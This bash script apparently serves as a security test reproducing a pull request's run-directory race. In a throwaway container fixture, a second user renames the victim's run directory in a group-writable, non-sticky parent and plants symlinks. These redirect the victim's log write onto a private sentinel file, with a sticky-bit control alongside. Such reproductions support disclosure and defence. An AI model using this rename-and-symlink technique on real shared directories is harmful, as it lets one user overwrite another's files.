#!/usr/bin/env bash
# Synthetic-only reproduction of PR #105's prepare_run_dir parent-entry race.
# Requires an isolated Linux test container, root, setpriv, and two distinct UIDs.
set -Eeuo pipefail
umask 077

if [[ "$(id -u)" != 0 ]]; then
    echo "BLOCK_TEST_REQUIRES_ROOT_FIXTURE_SETUP" >&2
    exit 2
fi
command -v setpriv >/dev/null
VICTIM_UID=${VICTIM_UID:-1000}
SHARED_GID=${SHARED_GID:-1001}
ATTACKER_UID=${ATTACKER_UID:-1001}
if [[ "$VICTIM_UID" == "$ATTACKER_UID" ]]; then
    echo "BLOCK_TEST_REQUIRES_DISTINCT_UIDS" >&2
    exit 2
fi

ROOT=$(mktemp -d /tmp/jarvis-transverse-parent-race.XXXXXX)
trap 'rm -rf -- "$ROOT"' EXIT
chmod 0755 "$ROOT"

cat > "$ROOT/helper.sh" <<'HELPER'
prepare_run_dir() {
    local base=$1
    if [[ -L "$base" || ( -e "$base" && ! -d "$base" ) ]]; then
        printf 'BLOCK_M01R_RUN_DIR_BASE_UNSAFE\n' >&2
        return 2
    fi
    if [[ ! -e "$base" ]]; then
        mkdir -m 700 -- "$base" || {
            printf 'BLOCK_M01R_RUN_DIR_BASE_CREATE\n' >&2
            return 2
        }
    fi
    if [[ -L "$base" || ! -d "$base" ]]; then
        printf 'BLOCK_M01R_RUN_DIR_BASE_CHANGED\n' >&2
        return 2
    fi
    mktemp -d "$base/oracle-m01r.XXXXXXXX"
}
HELPER
chmod 0644 "$ROOT/helper.sh"

BASE="$ROOT/var"
OUT="$ROOT/attacker-owned"
mkdir -m 0770 "$BASE"
mkdir -m 0777 "$OUT"
chown "$VICTIM_UID:$SHARED_GID" "$BASE"
chown "$ATTACKER_UID:$SHARED_GID" "$OUT"

RUN_DIR=$(setpriv --reuid="$VICTIM_UID" --regid="$SHARED_GID" --clear-groups \
    bash -c 'umask 077; source "$1"; prepare_run_dir "$2"' _ "$ROOT/helper.sh" "$BASE")
[[ -d "$RUN_DIR" && ! -L "$RUN_DIR" ]]
[[ "$(stat -c '%a' "$RUN_DIR")" == 700 ]]
printf 'PASS_PRIVATE_RUN_DIR_CREATED uid=%s mode=700\n' "$VICTIM_UID"

# Victim-owned sentinel is writable by the victim but unreadable to the attacker.
VICTIM_HOME="$ROOT/victim-owned"
mkdir -m 0700 "$VICTIM_HOME"
chown "$VICTIM_UID:$SHARED_GID" "$VICTIM_HOME"
SENTINEL="$VICTIM_HOME/sentinel"
printf 'preserve-me\n' | \
    setpriv --reuid="$VICTIM_UID" --regid="$SHARED_GID" --clear-groups \
    tee "$SENTINEL" >/dev/null
[[ "$(stat -c '%a' "$SENTINEL")" == 600 ]]
printf 'PASS_VICTIM_SENTINEL_PRIVATE mode=600\n'

# Distinct UID, same writable group: parent lacks sticky bit, so it can rename
# the victim-owned 0700 run directory and replace its pathname with a symlink.
# It then plants a log-name symlink to the victim-owned sentinel.
setpriv --reuid="$ATTACKER_UID" --regid="$SHARED_GID" --clear-groups \
    bash -c 'mv -- "$1" "$2/held-run"; ln -s -- "$3" "$1"; ln -s -- "$4" "$3/oracle-m01r-stage.log"' _ "$RUN_DIR" "$BASE" "$OUT" "$SENTINEL"
[[ -L "$RUN_DIR" && -L "$OUT/oracle-m01r-stage.log" ]]
printf 'PASS_CROSS_UID_PARENT_AND_LOG_SYMLINKS uid=%s parent_mode=%s\n' \
    "$ATTACKER_UID" "$(stat -c '%a' "$BASE")"

printf 'cross-uid-redirection\n' | \
    setpriv --reuid="$VICTIM_UID" --regid="$SHARED_GID" --clear-groups \
    tee "$RUN_DIR/oracle-m01r-stage.log" >/dev/null
[[ "$(cat "$SENTINEL")" == "cross-uid-redirection" ]]
printf 'PASS_CROSS_UID_LOG_TARGET_OVERWRITE_REPRODUCED\n'

# Negative control: sticky parent owned by the victim prevents the other UID
# from renaming the victim-owned child directory.
STICKY_BASE="$ROOT/sticky-var"
STICKY_OUT="$ROOT/sticky-attacker-owned"
mkdir -m 1770 "$STICKY_BASE"
mkdir -m 0777 "$STICKY_OUT"
chown "$VICTIM_UID:$SHARED_GID" "$STICKY_BASE"
chown "$ATTACKER_UID:$SHARED_GID" "$STICKY_OUT"
STICKY_RUN=$(setpriv --reuid="$VICTIM_UID" --regid="$SHARED_GID" --clear-groups \
    bash -c 'umask 077; source "$1"; prepare_run_dir "$2"' _ "$ROOT/helper.sh" "$STICKY_BASE")
if setpriv --reuid="$ATTACKER_UID" --regid="$SHARED_GID" --clear-groups \
    mv -- "$STICKY_RUN" "$STICKY_BASE/held-run" 2>/dev/null; then
    echo "FAIL_STICKY_PARENT_ALLOWED_CROSS_UID_RENAME" >&2
    exit 1
fi
[[ -d "$STICKY_RUN" && ! -L "$STICKY_RUN" ]]
printf 'PASS_NEGATIVE_CONTROL_STICKY_PARENT uid=%s mode=%s\n' \
    "$VICTIM_UID" "$(stat -c '%a' "$STICKY_BASE")"

echo "RESULT=PASS_CROSS_UID_PARENT_RENAME_REDIRECTION_REPRODUCED"
